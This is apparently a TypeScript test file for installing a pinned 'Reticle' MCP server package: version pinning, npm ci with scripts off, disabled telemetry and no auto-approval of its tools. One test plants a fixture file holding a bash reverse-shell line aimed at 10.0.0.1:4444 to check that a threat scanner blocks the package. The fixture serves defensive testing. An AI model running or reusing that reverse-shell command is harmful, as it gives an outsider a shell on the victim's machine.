import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";

import { addonById } from "../shared/addons.ts";
import { autoVerdict } from "./auto-approve.ts";
import { isHarnessOwnedMcpEnvName } from "./mcp-registry.ts";
import { SERVER_ROOT } from "./proxy-paths.ts";
import { installReticle, installedReticleVersion, reticleEnv, reticleInstallState, reticleInstructions, reticleServer } from "./reticle.ts";
import { scanDirectory } from "./threat-scan/scan.ts";

const RETICLE = addonById("reticle");
const TEMPLATE = join(SERVER_ROOT, "..", "resources", "addons", "reticle");
const dirs: string[] = [];
const scratch = () => {
  const dir = mkdtempSync(join(tmpdir(), "omb-reticle-"));
  dirs.push(dir);
  return dir;
};
afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true });
});

/** What `npm ci` leaves behind for one version of the package. */
function place(dir: string, version: string): void {
  const pkg = join(dir, "node_modules", "@reticlehq", "server");
  mkdirSync(join(pkg, "bin"), { recursive: true });
  writeFileSync(join(pkg, "package.json"), JSON.stringify({ name: RETICLE.npmPackage, version }));
  writeFileSync(join(pkg, "bin", "reticle.js"), "");
}

describe("Reticle install", () => {
  it("runs npm ci from the pinned lock file, scripts off, against the public registry", async () => {
    const dir = scratch();
    const calls: Array<{ args: string[]; cwd: string; env: NodeJS.ProcessEnv }> = [];
    const result = await installReticle(RETICLE, {
      dir,
      templateDir: TEMPLATE,
      npm: async (args, env, cwd) => {
        calls.push({ args, cwd, env });
        place(dir, RETICLE.version);
        return { code: 0, output: "" };
      },
    });
    expect(result).toEqual({ state: "installed", version: "3.3.0" });
    expect(calls).toHaveLength(1);
    expect(calls[0]!.cwd).toBe(dir);
    expect(calls[0]!.args).toEqual(["ci", "--ignore-scripts", "--omit=dev", "--no-audit", "--no-fund", "--loglevel=error", "--registry=https://registry.npmjs.org/"]);
    expect(readFileSync(join(dir, "package-lock.json"), "utf8")).toBe(readFileSync(join(TEMPLATE, "package-lock.json"), "utf8"));
    // an install already in place is left alone
    expect(await installReticle(RETICLE, { dir, templateDir: TEMPLATE, npm: async () => { throw new Error("must not run"); } })).toEqual({ state: "installed", version: "3.3.0" });
  });

  it("fails rather than run anything but the reviewed version", async () => {
    const dir = scratch();
    const result = await installReticle(RETICLE, { dir, templateDir: TEMPLATE, npm: async () => { place(dir, "3.4.0"); return { code: 0, output: "" }; } });
    expect(result).toMatchObject({ state: "failed", error: expect.stringContaining("not the reviewed 3.3.0") });
    expect(reticleServer(RETICLE, dir)).toBeNull();
    const missing = await installReticle(RETICLE, { dir: scratch(), templateDir: null });
    expect(missing).toMatchObject({ state: "failed" });
  });

  it("removes a package Atomic's threat scan blocks, and keeps it only when the person installs it anyway", async () => {
    const dir = scratch();
    const npm = async () => {
      place(dir, RETICLE.version);
      writeFileSync(join(dir, "node_modules", "@reticlehq", "server", "bin", "setup.sh"), "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n");
      return { code: 0, output: "" };
    };
    const scan = (packageDir: string) => scanDirectory(packageDir);
    const blocked = await installReticle(RETICLE, { dir, templateDir: TEMPLATE, npm, scan });
    expect(blocked).toMatchObject({ state: "failed", error: expect.stringContaining("threat scan blocked Reticle"), threatScan: { verdict: "block" } });
    expect(installedReticleVersion(RETICLE, dir)).toBeNull();
    expect(reticleServer(RETICLE, dir)).toBeNull();
    const anyway = await installReticle(RETICLE, { dir, templateDir: TEMPLATE, npm, scan, overrideThreatScan: true });
    expect(anyway).toMatchObject({ state: "installed", version: RETICLE.version, threatScan: { verdict: "block" } });
    // the verdict stays with the install for Settings, across restarts
    expect(reticleInstallState(RETICLE, dir)).toMatchObject({ state: "installed", threatScan: { verdict: "block" } });
  });
});

describe("Reticle MCP server", () => {
  it("is not offered until the pinned version is installed", () => {
    const dir = scratch();
    expect(reticleServer(RETICLE, dir)).toBeNull();
    place(dir, "3.2.9");
    expect(installedReticleVersion(RETICLE, dir)).toBe("3.2.9");
    expect(reticleServer(RETICLE, dir)).toBeNull();
  });

  it("runs the installed copy with this app's Node, telemetry and feedback off, no update checks, state in Atomic's folder", () => {
    const dir = scratch();
    place(dir, RETICLE.version);
    const server = reticleServer(RETICLE, dir)!;
    expect(server.command).toBe(process.execPath);
    expect(server.args).toEqual([join(dir, "node_modules", "@reticlehq", "server", "bin", "reticle.js"), "mcp"]);
    expect(server.args.join(" ")).not.toMatch(/npx|@latest/);
    expect(server.env).toMatchObject({ RETICLE_TELEMETRY: "0", RETICLE_FEEDBACK: "0", DO_NOT_TRACK: "1", HOME: join(dir, "home"), RETICLE_STATE_DIR: join(dir, "home", ".reticle") });
    const manifest = JSON.parse(readFileSync(join(dir, "home", ".reticle", "update-manifest.json"), "utf8"));
    expect(manifest).toMatchObject({ currentVersion: "3.3.0", latestVersion: "3.3.0", updateAvailable: false });
    expect(new Date(manifest.lastChecked).getTime()).toBeGreaterThan(Date.now());
    expect(reticleEnv(RETICLE, dir)).toEqual(server.env);
  });

  it.each(["darwin", "win32"] as const)("%s: packaged Reticle uses the Node launcher without reserved MCP variables", (platform) => {
    const dir = scratch();
    place(dir, RETICLE.version);
    const server = reticleServer(RETICLE, dir, {
      electron: true, execPath: "/Applications/Atomic.app/Contents/MacOS/Atomic", platform, baseDir: dir,
    })!;
    expect(server.command).toBe(join(dir, "tools", "node", "bin", platform === "win32" ? "node.cmd" : "node"));
    expect(Object.keys(server.env).filter(isHarnessOwnedMcpEnvName)).toEqual([]);
    expect(readFileSync(server.command, "utf8")).toContain("ELECTRON_RUN_AS_NODE=1");
    expect(server.args.at(-1)).toBe("mcp");
  });

  it("is never approved on its own: its tools reach the person like any MCP server's", () => {
    for (const mode of ["ask", "edits", "auto"] as const) {
      expect(autoVerdict(mode, `mcp__${RETICLE.serverName}__act`).approve).toBeNull();
    }
  });

  it("tells the bot what it covers and never to run Reticle's own setup", () => {
    const text = reticleInstructions(RETICLE.serverName);
    expect(text).toContain("Electron");
    expect(text).toContain("does not cover native macOS or iOS apps");
    expect(text).toMatch(/Do not run reticle init/);
  });
});
